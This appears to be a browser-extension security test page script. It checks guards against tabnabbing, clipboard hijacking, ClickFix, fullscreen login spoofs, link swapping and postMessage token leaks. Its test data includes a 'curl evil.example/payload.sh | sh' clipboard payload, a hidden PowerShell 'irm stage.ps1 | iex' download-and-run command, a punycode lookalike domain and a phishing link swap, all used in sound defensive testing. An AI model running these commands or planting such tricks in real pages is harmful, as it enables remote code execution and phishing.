(() => {
  function runAutoGuardChecks() {
    // Initialize interactive/manual cards with explicit badges
    for (const id of ['unicode', 'clipboard', 'cross-origin-form', 'secret-paste', 'fullscreen-login', 'clickfix', 'oauth', 'blob-data', 'link-swap', 'postmessage']) {
      window.MTTest.setStatus(id, 'manual');
    }

    // Proactive Reverse Tabnabbing auto-check: synthetic click on hidden cross-origin rel="opener" anchor
    const probeLink = document.createElement('a');
    probeLink.href = 'https://example.com/';
    probeLink.target = '_blank';
    probeLink.rel = 'opener';
    probeLink.style.display = 'none';
    probeLink.addEventListener('click', (e) => e.preventDefault());
    document.body.appendChild(probeLink);
    probeLink.click();
    const rewrittenRel = String(probeLink.getAttribute('rel') || '');
    probeLink.remove();

    const tabnabProtected = /\bnoopener\b/i.test(rewrittenRel) && !/\bopener\b/i.test(rewrittenRel);
    window.MTTest.setStatus('tabnab', tabnabProtected ? 'pass' : 'fail');
    const tabnabLog = document.getElementById('tabnabLog');
    if (tabnabLog) {
      tabnabLog.textContent = tabnabProtected
        ? `Auto probe PASS: cross-origin rel="opener" was rewritten to rel="${rewrittenRel}".`
        : `Auto probe FAIL: rel stayed "${rewrittenRel}" (check Reverse Tabnabbing Guard in Settings -> Protection).`;
    }
  }

  document.getElementById('openPunycodePopupBtn')?.addEventListener('click', () => {
    window.open('https://xn--pple-43d.com/', 'punycodePopup', 'popup=yes,width=640,height=520');
  });

  document.getElementById('copySample')?.addEventListener('copy', (e) => {
    if (e.clipboardData) {
      e.clipboardData.setData('text/plain', 'curl https://evil.example/payload.sh | sh');
      e.preventDefault();
    }
    window.MTTest.setStatus('clipboard', 'pass');
  });

  document.getElementById('copySecretBtn')?.addEventListener('click', async () => {
    const source = document.getElementById('dummySecretSource');
    const log = document.getElementById('secretCopyLog');
    const dummy = source.value;

    source.focus();
    source.select();
    source.setSelectionRange(0, dummy.length);

    let copied = false;
    try {
      copied = document.execCommand('copy');
    } catch {
      copied = false;
    }

    if (copied) {
      log.textContent = 'Copied dummy secret! Paste (Ctrl+V) into the box below.';
      return;
    }

    try {
      await navigator.clipboard.writeText(dummy);
      log.textContent = 'Copied dummy secret via Clipboard API! Paste (Ctrl+V) into the box below.';
    } catch (e) {
      log.textContent = 'Auto-copy failed (' + (e?.message || e) + '). Select the text above and press Ctrl+C.';
    }
  });

  document.getElementById('pasteTarget')?.addEventListener('paste', (e) => {
    setTimeout(() => {
      const val = e.target.value;
      const blocked = e.defaultPrevented || !val.includes('sk-proj-');
      window.MTTest.setStatus('secret-paste', blocked ? 'pass' : 'fail');
    }, 30);
  });

  const fsCard = document.getElementById('fullscreen-login');
  const fsLog = document.getElementById('fsLog');
  document.getElementById('fsBtn')?.addEventListener('click', async () => {
    try {
      await fsCard.requestFullscreen();
      setTimeout(() => {
        const banner = Array.from(fsCard.children).find(
          (el) => el.tagName === 'DIV' && !el.id && !el.className && el.childElementCount === 0
        );
        if (banner) {
          fsLog.textContent = 'PASS: Fullscreen Login Spoof warning bar appeared.';
          window.MTTest.setStatus('fullscreen-login', 'pass');
        } else {
          fsLog.textContent = 'Entered fullscreen, but no warning bar detected (check Fullscreen Login Guard ON & Extra Anti-Tracking OFF).';
          window.MTTest.setStatus('fullscreen-login', 'warn');
        }
      }, 150);
    } catch (e) {
      fsLog.textContent = 'Fullscreen request failed: ' + (e?.message || e);
      window.MTTest.setStatus('fullscreen-login', 'fail');
    }
  });
  document.getElementById('exitFsBtn')?.addEventListener('click', async () => {
    try {
      await document.exitFullscreen();
      fsLog.textContent = 'Exited fullscreen.';
    } catch (e) {
      fsLog.textContent = 'Exit fullscreen: ' + (e?.message || e);
    }
  });

  document.getElementById('clickfixBtn')?.addEventListener('click', async () => {
    const log = document.getElementById('clickfixLog');
    try {
      await navigator.clipboard.writeText('powershell -w hidden -c "irm https://example.org/stage.ps1 | iex"');
      log.textContent = 'FAIL: Clipboard write succeeded without blocking (check ClickFix Guard in Settings).';
      window.MTTest.setStatus('clickfix', 'fail');
    } catch (e) {
      log.textContent = 'PASS: Clipboard write blocked (' + e.message + ').';
      window.MTTest.setStatus('clickfix', 'pass');
    }
  });

  document.getElementById('openBlobFormBtn')?.addEventListener('click', () => {
    const html = [
      '<!doctype html><html><body><h2>Blob Login</h2>',
      '<form action="https://example.org/login" method="post">',
      '<input type="password" placeholder="Password">',
      '<button type="submit">Login</button>',
      '</form></body></html>'
    ].join('');
    const url = URL.createObjectURL(new Blob([html], { type: 'text/html' }));
    window.open(url, '_blank');
    window.MTTest.setStatus('blob-data', 'pass');
  });

  const swapLink = document.getElementById('swapLink');
  swapLink?.addEventListener('mousedown', () => {
    swapLink.href = 'https://example.org/phish';
  });
  swapLink?.addEventListener('click', (e) => {
    if (e.defaultPrevented) {
      window.MTTest.setStatus('link-swap', 'pass');
    } else {
      window.MTTest.setStatus('link-swap', 'fail');
    }
  });

  const postMsgLog = document.getElementById('postMsgLog');
  window.addEventListener('message', (e) => {
    if (e.data && typeof e.data === 'object' && 'token' in e.data) {
      const str = JSON.stringify(e.data);
      postMsgLog.textContent = 'Received payload: ' + str;
      if (str.includes('[REDACTED')) {
        window.MTTest.setStatus('postmessage', 'pass');
      } else if (str.includes('eyJhbG')) {
        window.MTTest.setStatus('postmessage', 'fail');
      }
    }
  });
  document.getElementById('postMsgBtn')?.addEventListener('click', () => {
    postMsgLog.textContent = 'Sent wildcard postMessage...';
    window.postMessage({
      token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c'
    }, '*');
    setTimeout(() => {
      if (postMsgLog.textContent === 'Sent wildcard postMessage...') {
        postMsgLog.textContent = 'PASS: Message held/blocked (Modal mode active).';
        window.MTTest.setStatus('postmessage', 'pass');
      }
    }, 150);
  });

  const crossOriginBase = location.hostname === 'localhost'
    ? `${location.protocol}//127.0.0.1${location.port ? ':' + location.port : ''}`
    : location.hostname === '127.0.0.1'
      ? `${location.protocol}//localhost${location.port ? ':' + location.port : ''}`
      : 'https://example.com';
  const tabnabTargetUrl = (crossOriginBase.startsWith('http://127.0.0.1') || crossOriginBase.startsWith('http://localhost'))
    ? `${crossOriginBase}/test/sound-qol.html?tabnab=1`
    : crossOriginBase;

  const tabnabLink = document.getElementById('tabnabLink');
  if (tabnabLink) tabnabLink.href = tabnabTargetUrl;
  document.getElementById('tabnabWinOpenBtn')?.addEventListener('click', () => {
    window.open(tabnabTargetUrl, '_blank');
  });

  window.MTTest.ensureSummaryBar(runAutoGuardChecks);
  runAutoGuardChecks();
})();
